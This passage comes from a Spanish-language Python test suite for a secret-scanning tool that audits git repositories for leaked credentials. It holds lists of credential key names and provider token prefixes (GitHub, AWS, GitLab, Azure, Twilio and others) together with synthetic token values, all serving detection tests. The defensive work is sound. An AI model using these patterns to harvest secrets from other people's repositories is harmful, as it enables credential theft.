        token = _crear_token_github()
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(Path(tmp) / "repo")
            (repo / "a.py").write_text(f'TOKEN="{token}"\n', encoding="utf-8")
            inf = va.auditar(str(repo), historial=False, sin_huella=True)
            self.assertTrue(inf.hallazgos)
            self.assertTrue(all(h.huella is None for h in inf.hallazgos))
            inf2 = va.auditar(str(repo), historial=False)
            self.assertTrue(all(h.huella is not None for h in inf2.hallazgos))

    def test_main_captura_oserror_devuelve_3(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            with mock.patch.object(va, "auditar", side_effect=OSError("disco lleno")):
                err = io.StringIO()
                with redirect_stderr(err):
                    codigo = va.main([str(Path(tmp))])
                self.assertEqual(codigo, va.SALIDA_FALLA)


class TestOcultarYHeadSinCommitsH13(unittest.TestCase):
    def test_redacta_query_params_sensibles(self) -> None:
        casos = [
            ("https://host/repo?access_token=SECRETO123", "https://host/repo?access_token=***"),
            ("https://host/x?token=abc&pagina=2", "https://host/x?token=***&pagina=2"),
            ("https://host/x?X-Amz-Signature=deadbeef", "https://host/x?X-Amz-Signature=***"),
            ("https://host/x?code=AUTH123&state=xyz", "https://host/x?code=***&state=xyz"),
        ]
        for entrada, esperado in casos:
            with self.subTest(entrada=entrada):
                self.assertEqual(va.ocultar_credenciales_url(entrada), esperado)
        self.assertEqual(va.ocultar_credenciales_url("https://user:pw@host/repo"), "https://***@host/repo")

    def test_no_redacta_url_sin_credenciales(self) -> None:
        self.assertEqual(va.ocultar_credenciales_url("https://host/repo/path?page=2"), "https://host/repo/path?page=2")

    def test_auditar_repositorio_sin_commits_no_falla(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(Path(tmp) / "repo")  # git init sin commits (HEAD no nato)
            (repo / "a.txt").write_text("hola\n", encoding="utf-8")
            informe = va.auditar(str(repo), historial=True)
            self.assertGreaterEqual(informe.archivos_revisados, 1)


class TestRegresionClavesConPrefijoN1(unittest.TestCase):
    VALOR = "Xk9" + "mP2vQ7wL4z"

    def _generica(self, linea: str, ruta: str = "app.py") -> list:
        res = va.escanear_contenido((linea + "\n").encode("utf-8"), ruta)
        return [h for h in res if h["categoria"] == va.GENERICA]

    def test_claves_sin_comillas_con_prefijo(self) -> None:
        claves = [
            "db_" + "password",
            "my" + "ApiKey",
            "config." + "api_token",
            "stripe_" + "secret",
            "client_" + "secret",
            "DB_" + "PASSWORD",
            "pass" + "word",
            "self.aws_" + "access_key",
        ]
        for clave in claves:
            for sep in (" = ", ": ", "="):
                with self.subTest(clave=clave, sep=sep):
                    linea = f'{clave}{sep}"{self.VALOR}"'
                    self.assertTrue(self._generica(linea), f"no detectó {linea!r}")
        # Comillas simples y objetos JS/TS
        self.assertTrue(self._generica("const client_" + "secret = '" + self.VALOR + "';", "app.ts"))
        self.assertTrue(self._generica("{ client_" + "secret: \"" + self.VALOR + "\" }", "app.js"))

    def test_respeta_sufijos_no_secretos(self) -> None:
        for clave in ("db_password_" + "error", "myApiKey" + "Url", "api_token." + "timeout", "client_secret-" + "label"):
            with self.subTest(clave=clave):
                self.assertEqual(self._generica(f'{clave} = "{self.VALOR}"'), [])

    def test_sin_redos_en_entradas_largas(self) -> None:
        import time

        entradas = [
            "a." * 32768,
            "a-" * 32768,
            "a_" * 32768,
            "a" * 65536,
            "password" * 8192,
            ("db_" + "password.") * 7000,
            '"' + "a." * 32768,
            "x " * 32768,
        ]
        for entrada in entradas:
            datos = entrada.encode("utf-8")
            with self.subTest(prefijo=entrada[:12], largo=len(datos)):
                inicio = time.perf_counter()
                va.escanear_contenido(datos, ".env")
                va.escanear_contenido(datos, "app.py")
                duracion = time.perf_counter() - inicio
                self.assertLess(duracion, 1.0, f"{duracion:.2f}s: posible ReDoS")


class TestHuellaHmacM8(unittest.TestCase):
    def test_huella_no_es_sha256_sin_sal_y_es_estable_en_la_corrida(self) -> None:
        import hashlib

        valor = b"hunter2hunter2"
        self.assertEqual(va.huella(valor), va.huella(valor))
        self.assertEqual(len(va.huella(valor)), 12)
        self.assertNotEqual(va.huella(valor), hashlib.sha256(valor).hexdigest()[:12])
        self.assertNotEqual(va.huella(valor), va.huella(b"otro-valor-123"))

    def test_huella_cambia_entre_corridas(self) -> None:
        codigo = "import sanigit; print(sanigit.huella(b'hunter2hunter2'))"
        carpeta = str(Path(va.__file__).resolve().parent)
        salidas = {
            subprocess.run([sys.executable, "-c", codigo], cwd=carpeta, capture_output=True, text=True, check=True).stdout
            for _ in range(2)
        }
        self.assertEqual(len(salidas), 2)

    def test_huella_e_id_base_usan_pbkdf2_hmac(self) -> None:
        import hashlib

        valor = b"hunter2hunter2"
        self.assertGreaterEqual(va._ITERACIONES_KDF, 100_000)
        esperado = hashlib.pbkdf2_hmac("sha256", valor, va._CLAVE_HUELLA, va._ITERACIONES_KDF, dklen=16).hex()[:12]
        self.assertEqual(va.huella(valor), esperado)
        sal = "ab" * 16
        partes = (valor, b"app.py", b"github-token")
        carga = b"".join(len(campo).to_bytes(8, "big") + campo for campo in partes)
        esperado_id = hashlib.pbkdf2_hmac("sha256", carga, bytes.fromhex(sal), va._ITERACIONES_KDF, dklen=16).hex()[:12]
        self.assertEqual(va._id_base(sal, valor, "app.py", "github-token"), esperado_id)


class TestDistBuildFueraDeGitM3(unittest.TestCase):
    def test_dist_y_build_se_revisan_fuera_de_git(self) -> None:
        token = _crear_token_github()
        clave_front = "VITE_" + "OPENAI_API_KEY"
        with tempfile.TemporaryDirectory() as tmp:
            carpeta = Path(tmp) / "web"
            (carpeta / "dist" / "assets").mkdir(parents=True)
            (carpeta / "build").mkdir()
            (carpeta / "dist" / "assets" / "index.js").write_text(
                f'const e={{{clave_front}:"sk-{"aB1cD2eF3g" * 4}"}};\n', encoding="utf-8"
            )
            (carpeta / "build" / "main.js").write_text(f'var t="{token}";\n', encoding="utf-8")
            informe = va.auditar(str(carpeta), historial=False)
            archivos = {h.archivo for h in informe.hallazgos}
            self.assertIn("dist/assets/index.js", archivos)
            self.assertIn("build/main.js", archivos)
            self.assertTrue(any(h.categoria == "github_token" for h in informe.hallazgos))


class TestReferenciaM4(unittest.TestCase):
    CLAVE = "DB_" + "PASSWORD"

    def _res(self, valor: str) -> list:
        return va.escanear_contenido(f'{self.CLAVE}="{valor}"\n'.encode("utf-8"), ".env")

    def test_contrasenas_reales_no_se_descartan(self) -> None:
        for valor in ("$Tr0ngPassw0rd9", "Passw0rd(12345)", "{Xk9#mP2!vQ7}", "p@ss{w0rd}!x9Z", "$9aB!c7dE"):
            with self.subTest(valor=valor):
                self.assertTrue(self._res(valor), f"descartó la contraseña real {valor!r}")

    def test_referencias_inequivocas_se_descartan(self) -> None:
        for valor in (
            "$" + "{DB_SECRET_KEY}",
            "$DB_PASSWORD_PROD",
            "$db_password_prod",
            "%DB_PASSWORD%",
            "{env:DB_PASSWORD}",
            "{db_password}",
            "os.environ[DB_PASS]",
            "getenv(DB_PASSWORD)",
            "{{ secrets.API_KEY }}",
        ):
            with self.subTest(valor=valor):
                self.assertEqual(self._res(valor), [])
        sq = va.escanear_contenido(b"password = 'env(\"DB_PASSWORD\")'\n", "app.py")
        self.assertEqual([h for h in sq if h["categoria"] == va.GENERICA], [])

    def test_sin_redos_en_referencias_y_llamadas_largas(self) -> None:
        import time

        for ref in ("getenv()", 'get_secret("DB_PASS", 1)'):
            with self.subTest(ref=ref):
                self.assertEqual(self._res(ref), [])
        self.assertTrue(self._res("Passw0rd(12345)"))
        payloads = (
            b"getenv(" + b" " * 20_000 + b"!",
            b"${a" * 10_000,
            b"$(a" * 10_000,
            b"{{a" * 10_000,
        )
        t0 = time.perf_counter()
        for payload in payloads:
            va.parece_aleatorio(payload, 3.0)
        elapsed = time.perf_counter() - t0
        self.assertLess(elapsed, 0.25, f"REFERENCIA demasiado lenta: {elapsed:.3f}s")


class TestSalidasConRutaInvalidaB1(unittest.TestCase):
    def test_json_y_csv_en_ruta_inexistente_devuelven_3(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            carpeta = Path(tmp) / "c"
            carpeta.mkdir()
            (carpeta / "a.txt").write_text("hola\n", encoding="utf-8")
            for opcion in ("--json", "--csv"):
                with self.subTest(opcion=opcion):
                    err = io.StringIO()
                    with redirect_stdout(io.StringIO()), redirect_stderr(err):
                        codigo = va.main([str(carpeta), opcion, str(Path(tmp) / "no" / "existe" / "x.out")])
                    self.assertEqual(codigo, va.SALIDA_FALLA)
                    self.assertIn("No pude escribir el informe", err.getvalue())


class TestIntegridadAuditoria(unittest.TestCase):
    def setUp(self) -> None:
        temporal = tempfile.TemporaryDirectory()
        self.addCleanup(temporal.cleanup)
        self.repo = _init_repo(Path(temporal.name) / "repo")

    def ejecutar(self, *args: str) -> int:
        self.salida = io.StringIO()
        self.errores = io.StringIO()
        with redirect_stdout(self.salida), redirect_stderr(self.errores):
            return va.main([str(self.repo), *args])

    def test_exportar_no_reemplaza_codigo_ni_informes(self) -> None:
        fuente = self.repo / "app.py"
        original = b"print('hola')\r\n"
        for opcion in ("--json", "--csv"):
            with self.subTest(opcion=opcion):
                fuente.write_bytes(original)
                self.assertEqual(self.ejecutar(opcion, str(fuente)), va.SALIDA_FALLA)
                self.assertEqual(fuente.read_bytes(), original)
        informe = va.Informe(objetivo="prueba", generado="hoy")
        for exportar in (va.escribir_csv, va.escribir_json):
            with self.assertRaises(FileExistsError):
                exportar(informe, fuente)
            self.assertEqual(fuente.read_bytes(), original)

    def test_destinos_incompatibles_no_dejan_exportaciones_parciales(self) -> None:
        destino = self.repo / "informe"
        self.assertEqual(self.ejecutar("--json", str(destino), "--csv", str(destino)), va.SALIDA_USO)
        self.assertFalse(destino.exists())
        indice = self.repo / ".git" / "index"
        self.assertEqual(self.ejecutar("--json", str(destino), "--csv", str(indice)), va.SALIDA_FALLA)
        self.assertFalse(destino.exists())
        self.assertFalse(indice.exists())

    def test_auditar_con_cambios_locales_preserva_disco_indice_y_head(self) -> None:
        fuente = self.repo / "app.py"
        fuente.write_bytes(b"print(1)\n")
        _ejecutar_git(self.repo, "add", ".")
        _ejecutar_git(self.repo, "commit", "-m", "base")
        fuente.write_text("# " + _crear_token_github(), encoding="utf-8")
        _ejecutar_git(self.repo, "add", ".")
        fuente.write_bytes(b"print(2)\n")
        (self.repo / "nuevo.py").write_bytes(b"print(3)\n")

        def instantanea():
            return {p: p.read_bytes() for p in self.repo.rglob("*") if p.is_file()}

        antes = instantanea()
        for args, esperado in [((), 0), (("--solo-actual",), 0), (("--staged",), 1)]:
            with self.subTest(args=args):
                self.assertEqual(self.ejecutar(*args, "--json", "-"), esperado)
                self.assertEqual(len(json.loads(self.salida.getvalue())["hallazgos"]), esperado)
                self.assertEqual(instantanea(), antes)

    def test_indice_ilegible_no_es_resultado_limpio(self) -> None:
        (self.repo / ".git" / "index").write_bytes(b"indice incompleto")
        self.assertEqual(self.ejecutar("--staged", "--json", "-"), va.SALIDA_FALLA)
        self.assertEqual(self.salida.getvalue(), "")

    def test_indice_ajeno_se_rechaza_y_limites_invalidos_son_error_de_uso(self) -> None:
        otro = self.repo.parent / "index.lock"
        otro.write_bytes(b"prueba")
        with mock.patch.dict(os.environ, {"GIT_INDEX_FILE": str(otro)}):
            self.assertEqual(self.ejecutar("--staged"), va.SALIDA_FALLA)
            self.assertIn("no pertenece", self.errores.getvalue())
        for limite in ("inf", "nan", "1e308", "0"):
            with self.subTest(limite=limite):
                self.assertEqual(self.ejecutar("--max-mb", limite), va.SALIDA_USO)

    def test_hook_lee_el_indice_temporal_del_commit(self) -> None:
        fuente = self.repo / "demo.py"
        fuente.write_bytes(b"print(42)\n")
        _ejecutar_git(self.repo, "add", ".")
        _ejecutar_git(self.repo, "commit", "-m", "base")
        inicial = _ejecutar_git(self.repo, "rev-parse", "HEAD")
        _ejecutar_git(self.repo, "config", "core.hooksPath", ".git/hooks")
        hook = self.repo / ".git" / "hooks" / "pre-commit"
        hook.parent.mkdir(exist_ok=True)
        hook.write_bytes(b'#!/bin/sh\nexec "$PYTHON_TEST" -B "$SANIGIT_TEST" . --staged --sin-huella\n')
        hook.chmod(0o755)
        entorno = {
            "PYTHON_TEST": Path(sys.executable).as_posix(),
            "SANIGIT_TEST": Path(va.__file__).resolve().as_posix(),
        }
        fuente.write_text("# " + _crear_token_github(), encoding="utf-8")
        original = fuente.read_bytes()
        for opciones in (("-a",), ("--only", fuente.name)):
            with self.subTest(opciones=opciones):
                with self.assertRaises(subprocess.CalledProcessError) as fallo:
                    _ejecutar_git(self.repo, "commit", "-m", "prueba", *opciones, env_extra=entorno)
                self.assertIn("demo.py", fallo.exception.stderr)
                self.assertEqual(inicial, _ejecutar_git(self.repo, "rev-parse", "HEAD"))
                self.assertEqual(fuente.read_bytes(), original)
        fuente.write_bytes(b"print(43)\n")
        _ejecutar_git(self.repo, "commit", "-am", "limpio", env_extra=entorno)
        self.assertNotEqual(inicial, _ejecutar_git(self.repo, "rev-parse", "HEAD"))

    def test_objeto_ausente_no_es_resultado_limpio(self) -> None:
        ausente = "1" * len(_ejecutar_git(self.repo, "hash-object", ".git/HEAD"))
        _ejecutar_git(self.repo, "update-index", "--add", "--cacheinfo", "100644", ausente, "app.py")
        self.assertEqual(self.ejecutar("--staged"), va.SALIDA_FALLA)
        with self.assertRaises(va.FallaGit):
            list(va._leer_blobs(self.repo, [ausente]))

    def test_staged_respeta_limite_antes_de_leer_el_blob(self) -> None:
        (self.repo / "grande.txt").write_bytes(b"a" * 1024)
        _ejecutar_git(self.repo, "add", ".")
        with mock.patch.object(va, "_git", wraps=va._git) as git, mock.patch.object(
            va, "_leer_blobs", wraps=va._leer_blobs
        ) as leer:
            self.assertEqual(self.ejecutar("--staged", "--max-mb", "0.0001"), va.SALIDA_HALLAZGOS)
        self.assertFalse(any(c.args[1] == "show" for c in git.call_args_list))
        self.assertFalse(any(c.args[1] for c in leer.call_args_list))
        self.assertIn("grande.txt (staged)", self.salida.getvalue())

    def test_error_de_lectura_no_es_resultado_limpio(self) -> None:
        (self.repo / "app.py").write_bytes(b"print(1)\n")
        with mock.patch.object(Path, "read_bytes", side_effect=PermissionError("sin acceso")):
            self.assertEqual(self.ejecutar("--permitir-omitidos"), va.SALIDA_FALLA)
        self.assertNotIn("Sin hallazgos", self.salida.getvalue())

    def test_sin_huella_conserva_aviso_de_version_solo_en_head(self) -> None:
        fuente = self.repo / "app.py"
        fuente.write_text("# " + _crear_token_github(), encoding="utf-8")
        _ejecutar_git(self.repo, "add", ".")
        _ejecutar_git(self.repo, "commit", "-m", "base")
        fuente.write_bytes(b"print(2)\n")
        self.assertEqual(self.ejecutar("--solo-actual", "--sin-huella"), va.SALIDA_HALLAZGOS)
        self.assertIn("modificado o borrado en disco", self.salida.getvalue())
        self.assertNotIn("· huella", self.salida.getvalue())

    def test_historial_evalua_el_mismo_contenido_segun_su_ruta_original(self) -> None:
        valor = _unir("aB9cD8eF", "gH7iJ6kL", "mN5oP4qR")
        (self.repo / "base.yml").write_text("db.password: " + valor + "\n", encoding="utf-8")
        _ejecutar_git(self.repo, "add", ".")
        _ejecutar_git(self.repo, "commit", "-m", "configuracion")
        inicial = _ejecutar_git(self.repo, "rev-parse", "HEAD")
        _ejecutar_git(self.repo, "mv", "base.yml", "base.txt")
        _ejecutar_git(self.repo, "commit", "-m", "renombrar")
        self.assertEqual(self.ejecutar("--solo-actual"), va.SALIDA_LIMPIA)
        informe = va.auditar(str(self.repo))
        self.assertEqual([(h.archivo, h.commit) for h in informe.hallazgos], [("base.yml", inicial)])

    def test_copia_local_no_oculta_exposicion_del_historial(self) -> None:
        archivo = self.repo / "demo.py"
        datos = "# " + _crear_token_github()
        archivo.write_text(datos, encoding="utf-8")
        _ejecutar_git(self.repo, "add", ".")
        _ejecutar_git(self.repo, "commit", "-m", "base")
        archivo.write_bytes(b"print(1)\n")
        _ejecutar_git(self.repo, "commit", "-am", "limpiar")
        archivo.write_text(datos, encoding="utf-8")
        self.assertEqual(self.ejecutar(), va.SALIDA_HALLAZGOS)
        self.assertIn("en disco (sin commit)", self.salida.getvalue())
        self.assertIn("historial (commit", self.salida.getvalue())
        self.assertIn("rótalo", self.salida.getvalue())

    def test_presentacion_no_se_confunde_con_llave_en_bare_head_o_historial(self) -> None:
        (self.repo / "diapositivas.key").write_bytes(b"PK\x03\x04" + b"\0" * 64)
        _ejecutar_git(self.repo, "add", ".")
        _ejecutar_git(self.repo, "commit", "-m", "presentacion")
        bare = _crear_repo_bare(self.repo, self.repo.parent / "bare.git")
        self.assertEqual(va.auditar(str(bare)).hallazgos, [])
        (self.repo / "diapositivas.key").unlink()
        self.assertEqual(va.auditar(str(self.repo)).hallazgos, [])
        _ejecutar_git(self.repo, "commit", "-am", "retirar")
        self.assertEqual(va.auditar(str(self.repo)).hallazgos, [])

    def test_presentacion_actual_no_oculta_key_anterior_grande(self) -> None:
        archivo = self.repo / "demo.key"
        archivo.write_bytes(b"x" * 512)
        _ejecutar_git(self.repo, "add", ".")
        _ejecutar_git(self.repo, "commit", "-m", "base")
        archivo.write_bytes(b"PK\x03\x04" + b"\0" * 64)
        _ejecutar_git(self.repo, "commit", "-am", "presentacion")
        informe = va.auditar(str(self.repo), max_mb=0.0001)
        self.assertEqual([(h.archivo, h.lugar) for h in informe.hallazgos], [("demo.key", "historial")])

    def test_ruta_recreada_en_disco_conserva_historial(self) -> None:
        archivo = self.repo / ".env"
        archivo.touch()
        _ejecutar_git(self.repo, "add", "-f", ".env")
        _ejecutar_git(self.repo, "commit", "-m", "base")
        archivo.unlink()
        _ejecutar_git(self.repo, "commit", "-am", "retirar")
        archivo.touch()
        self.assertEqual({h.lugar for h in va.auditar(str(self.repo)).hallazgos}, {"actual", "historial"})

    def test_staged_lee_cambios_de_tipo_y_nombres_con_espacios(self) -> None:
        fuente = self.repo / "mi archivo.py"
        fuente.write_text("otro.py", encoding="utf-8")
        oid = _ejecutar_git(self.repo, "hash-object", "-w", fuente.name)
        _ejecutar_git(self.repo, "update-index", "--add", "--cacheinfo", "120000", oid, fuente.name)
        _ejecutar_git(self.repo, "commit", "-m", "enlace")
        fuente.write_text("# " + _crear_token_github(), encoding="utf-8")
        oid = _ejecutar_git(self.repo, "hash-object", "-w", fuente.name)
        _ejecutar_git(self.repo, "update-index", "--cacheinfo", "100644", oid, fuente.name)
        self.assertEqual(self.ejecutar("--staged"), va.SALIDA_HALLAZGOS)
        self.assertIn(fuente.name, self.salida.getvalue())

    def test_sin_huella_distingue_dos_valores_en_la_misma_linea(self) -> None:
        fuente = self.repo / "demo.py"
        primero = _crear_token_github()
        segundo = _crear_token_github("bC2dE3fG4")
        fuente.write_text("# " + primero + " " + segundo, encoding="utf-8")
        _ejecutar_git(self.repo, "add", ".")
        _ejecutar_git(self.repo, "commit", "-m", "base")
        fuente.write_text("# " + primero, encoding="utf-8")
        self.assertEqual(self.ejecutar("--sin-huella"), va.SALIDA_HALLAZGOS)
        self.assertEqual(self.salida.getvalue().count("confirmado en HEAD"), 2)
        self.assertEqual(self.salida.getvalue().count("modificado o borrado en disco"), 1)

    def test_gitignore_grande_no_se_vuelve_a_leer(self) -> None:
        (self.repo / ".gitignore").write_text(".env\n" * 100, encoding="utf-8")
        _ejecutar_git(self.repo, "add", ".")
        _ejecutar_git(self.repo, "commit", "-m", "base")
        bare = _crear_repo_bare(self.repo, self.repo.parent / "bare.git")
        for repo in (self.repo, bare):
            with self.subTest(repo=repo), mock.patch.object(Path, "read_text") as leer, mock.patch.object(
                va, "_leer_blobs", wraps=va._leer_blobs
            ) as blobs:
                informe = va.auditar(str(repo), max_mb=0.0001)
                self.assertIn(".gitignore", informe.omitidos_grandes)
                leer.assert_not_called()
                self.assertFalse(any(c.args[1] for c in blobs.call_args_list))

    def test_cli_real_exporta_sin_modificar_el_programa(self) -> None:
        programa = self.repo / "demo.py"
        programa.write_text("print(7 * 6)\n", encoding="utf-8")
        json_path = self.repo.parent / "resultado.json"
        csv_path = self.repo.parent / "resultado.csv"
        comando = [sys.executable, "-B", va.__file__, str(self.repo), "--json", str(json_path), "--csv", str(csv_path)]
        for esperado in (0, 3):
            resultado = subprocess.run(comando, capture_output=True, check=False)
            self.assertEqual(resultado.returncode, esperado, resultado.stderr)
            self.assertEqual(json.loads(json_path.read_text(encoding="utf-8"))["hallazgos"], [])
            self.assertTrue(csv_path.read_text(encoding="utf-8-sig").startswith("gravedad,"))
            self.assertEqual(subprocess.check_output([sys.executable, "-B", str(programa)]).strip(), b"42")


class TestBordesMenores(unittest.TestCase):
    def test_ocultar_url_con_barra_en_contrasena(self) -> None:
        self.assertEqual(va.ocultar_credenciales_url("https://user:pa/ss@host/repo"), "https://***@host/repo")
        self.assertEqual(va.ocultar_credenciales_url("https://tok3n@host/repo.git"), "https://***@host/repo.git")
        self.assertEqual(va.ocultar_credenciales_url("https://host/a@b"), "https://host/a@b")

    def test_escapa_c1_bidi_y_objetivo(self) -> None:
        h = va.Hallazgo("high", "github_token", "github-token", "a\x9b31m\u202eb.txt", linea=1)
        informe = va.Informe(objetivo="repo\x1b[2J\u2066x", generado="x", hallazgos=[h])
        buf = io.StringIO()
        va.imprimir(informe, "low", archivo=buf)
        salida = buf.getvalue()
        for crudo in ("\x9b", "\u202e", "\x1b", "\u2066"):
            self.assertNotIn(crudo, salida)
        for escapado in ("\\x9b", "\\u202e", "\\x1b", "\\u2066"):
            self.assertIn(escapado, salida)

    def test_falsos_positivos_de_ruta(self) -> None:
        for ruta in ("certs/cacert.pem", "server.pub.pem", ".env.template", ".env.production.example", ".env.sample"):
            with self.subTest(ruta=ruta):
                self.assertEqual(va.clasificar_ruta(ruta), [])
        self.assertTrue(va.clasificar_ruta("privkey.pem"))
        self.assertTrue(va.clasificar_ruta(".env.production"))
        self.assertTrue(va.clasificar_ruta("slides.key"))  # sin contenido no se puede descartar

    def test_keynote_zip_no_es_llave(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            carpeta = Path(tmp) / "c"
            carpeta.mkdir()
            (carpeta / "slides.key").write_bytes(b"PK\x03\x04" + b"\x00" * 64)
            (carpeta / "server.key").write_text("no es zip\n", encoding="utf-8")
            informe = va.auditar(str(carpeta), historial=False)
            archivos = {h.archivo for h in informe.hallazgos}
            self.assertNotIn("slides.key", archivos)
            self.assertIn("server.key", archivos)

    @unittest.skipIf(sys.platform.startswith(("win", "darwin")), "nombres no UTF-8 solo en Linux")
    def test_nombres_no_utf8_en_carpeta_y_staged(self) -> None:
        token = _crear_token_github()
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(Path(tmp) / "repo")
            nombre = os.fsdecode(b"conf\xff.py")
            (repo / nombre).write_text(f'T="{token}"\n', encoding="utf-8")
            informe = va.auditar(str(repo), historial=False)
            self.assertTrue(any(h.categoria == "github_token" for h in informe.hallazgos))
            json.dumps(informe.como_dict(), ensure_ascii=False).encode("utf-8")

            _ejecutar_git(repo, "add", "-A")
            staged = va.auditar(str(repo), staged=True)
            self.assertTrue(any(h.categoria == "github_token" and h.lugar == "staged" for h in staged.hallazgos))

    def test_borrar_directorio_sin_permisos(self) -> None:
        if hasattr(os, "geteuid") and os.geteuid() == 0:
            self.skipTest("root ignora permisos")
        tmp = Path(tempfile.mkdtemp())
        sub = tmp / "objetos" / "ab"
        sub.mkdir(parents=True)
        (sub / "obj").write_text("x", encoding="utf-8")
        os.chmod(sub / "obj", 0o400)
        os.chmod(sub, 0o500)
        try:
            va._borrar(tmp)
            self.assertFalse(tmp.exists())
        finally:
            if tmp.exists():
                for raiz, dirs, _ in os.walk(tmp):
                    for d in dirs:
                        os.chmod(os.path.join(raiz, d), 0o700)
                shutil.rmtree(tmp, ignore_errors=True)

    def test_excluir_en_cualquier_nivel(self) -> None:
        patrones = va._normalizar_exclusiones(["fixtures", "*.min.js"])
        self.assertTrue(va._ruta_excluida("fixtures/a.py", patrones))
        self.assertTrue(va._ruta_excluida("src/fixtures/a.py", patrones))
        self.assertTrue(va._ruta_excluida("web/app.min.js", patrones))
        self.assertFalse(va._ruta_excluida("src/fixture.py", patrones))
        anclado = va._normalizar_exclusiones(["tests/*"])
        self.assertFalse(va._ruta_excluida("src/tests/a.py", anclado))
        self.assertTrue(va._ruta_excluida("tests/a.py", anclado))


# Valores aleatorios fijos (generados una vez, sin relación con credenciales reales).
_GITLAB_VALOR = "AjcW-9lUHHGaN9RNl5lC"
_DO_VALOR = "3aa7becbc2038f6634d07084e4f2394de761ec61abf6d84f35da467bd3cea33d"
_SHOPIFY_VALOR = "C5D0d53B61e8Baeb2afC9Ee2B1e4a673"
_AZURE_VALOR = (
    "eqr+NebSZzaEk9GB0yOeHDgfy1r454BcXvSgABccubUF/FL/Pf03OBCjdzmnLB5sSptw3+cWaYd200QUUM2xog=="
)
_TWILIO_VALOR = "8e66d2ae4d6dcd7e07740fc7245fbd99"
_MAILGUN_VALOR = "e85e306cf93351ea28786fa53f702885"


def _detectados(texto: str, ruta: str = "app.py") -> list:
    return va.escanear_contenido((texto + "\n").encode("utf-8"), ruta)


class TestNuevasReglasProveedoresM14(unittest.TestCase):
    def test_gitlab_positivo(self) -> None:
        res = _detectados(_unir("glpat-", _GITLAB_VALOR))
        self.assertTrue(any(h["regla"] == "gitlab-token" and h["gravedad"] == "critical" for h in res), res)

    def test_gitlab_negativo_corto_o_placeholder(self) -> None:
        self.assertEqual(_detectados(_unir("glpat-", _GITLAB_VALOR[:8])), [])
        self.assertEqual(_detectados(_unir("glpat-", "A" * 20)), [])

    def test_digitalocean_positivo_todos_los_prefijos(self) -> None:
        for prefijo in ("dop_v1_", "doo_v1_", "dor_v1_"):
            with self.subTest(prefijo=prefijo):
                res = _detectados(_unir(prefijo, _DO_VALOR))
                self.assertTrue(any(h["regla"] == "digitalocean-token" for h in res), res)

    def test_digitalocean_negativo_corto_o_placeholder(self) -> None:
        self.assertEqual(_detectados(_unir("dop_v1_", _DO_VALOR[:16])), [])
        self.assertEqual(_detectados(_unir("dop_v1_", "0" * 64)), [])

    def test_shopify_positivo_todos_los_prefijos(self) -> None:
        for prefijo in ("shpat_", "shpca_", "shppa_", "shpss_"):
            with self.subTest(prefijo=prefijo):
                res = _detectados(_unir(prefijo, _SHOPIFY_VALOR))
                self.assertTrue(any(h["regla"] == "shopify-token" for h in res), res)

    def test_shopify_negativo_corto_o_placeholder(self) -> None:
        self.assertEqual(_detectados(_unir("shpat_", _SHOPIFY_VALOR[:10])), [])
        self.assertEqual(_detectados(_unir("shpat_", "a" * 32)), [])

    def test_azure_storage_positivo_accountkey_y_sharedaccesskey(self) -> None:
        for clave in ("AccountKey=", "SharedAccessKey="):
            with self.subTest(clave=clave):
                res = _detectados(_unir(clave, _AZURE_VALOR), "appsettings.json")
                self.assertTrue(any(h["regla"] == "azure-storage-key" and h["gravedad"] == "critical" for h in res), res)

    def test_azure_storage_negativo_corto_o_placeholder(self) -> None:
        self.assertEqual(_detectados(_unir("AccountKey=", "abc123"), ".env"), [])
        self.assertEqual(_detectados(_unir("AccountKey=", "A" * 88), ".env"), [])

    def test_twilio_positivo(self) -> None:
        res = _detectados(_unir("SK", _TWILIO_VALOR))
        self.assertTrue(any(h["regla"] == "twilio-api-key" and h["gravedad"] == "high" for h in res), res)

    def test_twilio_negativo_corto_placeholder_o_sin_limite(self) -> None:
        self.assertEqual(_detectados(_unir("SK", _TWILIO_VALOR[:8])), [])
        self.assertEqual(_detectados(_unir("SK", "0" * 32)), [])
        # 33 caracteres hexadecimales: el lookahead impide tomar un identificador más largo.
        self.assertEqual(_detectados(_unir("SK", _TWILIO_VALOR, "f")), [])

    def test_mailgun_positivo(self) -> None:
        res = _detectados(_unir("key-", _MAILGUN_VALOR))
        self.assertTrue(any(h["regla"] == "mailgun-api-key" and h["gravedad"] == "high" for h in res), res)

    def test_mailgun_negativo_corto_placeholder_o_con_prefijo_de_palabra(self) -> None:
        self.assertEqual(_detectados(_unir("key-", _MAILGUN_VALOR[:8])), [])
        self.assertEqual(_detectados(_unir("key-", "0" * 32)), [])
        self.assertEqual(_detectados(_unir("monkey-", _MAILGUN_VALOR)), [])


class TestIgnoreEnLineaYBaseline(unittest.TestCase):
    def test_ignore_en_linea_suprime_solo_su_linea(self) -> None:
        token_a = _crear_token_github()
        token_b = _crear_token_github("zZ9yY8xX7")
        contenido = f'A="{token_a}"  # sanigit:ignore\nB="{token_b}"\n'.encode("utf-8")
        res = va.escanear_contenido(contenido, "app.py")
        self.assertEqual([r["linea"] for r in res], [2])
        filas, suprimidos = va._escanear(contenido, "app.py", None)
        self.assertEqual(suprimidos, 1)
        self.assertEqual([r["linea"] for r in filas], [2])

        # La marca es sensible a mayúsculas: no suprime.
        mayus = f'A="{token_a}"  # SANIGIT:IGNORE\n'.encode("utf-8")
        self.assertEqual(len(va.escanear_contenido(mayus, "app.py")), 1)

    def test_ignore_no_aplica_a_binarios(self) -> None:
        aws = _crear_token_aws()
        contenido = b"\x00\x01" + f"K={aws}  # sanigit:ignore\n".encode("utf-8")
        filas, suprimidos = va._escanear(contenido, "datos.bin", None)
        self.assertEqual(suprimidos, 0)
        self.assertTrue(filas)

    def test_ignore_en_historial_y_cli_cuenta_suprimidos(self) -> None:
        token = _crear_token_github()
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(Path(tmp) / "repo")
            (repo / "a.py").write_text(f'TOKEN="{token}"  # sanigit:ignore\n', encoding="utf-8")
            _ejecutar_git(repo, "add", ".")
            _ejecutar_git(repo, "commit", "-m", "init")
            (repo / "a.py").write_text("x = 1\n", encoding="utf-8")
            _ejecutar_git(repo, "add", ".")
            _ejecutar_git(repo, "commit", "-m", "limpio")

            buf_out, buf_err = io.StringIO(), io.StringIO()
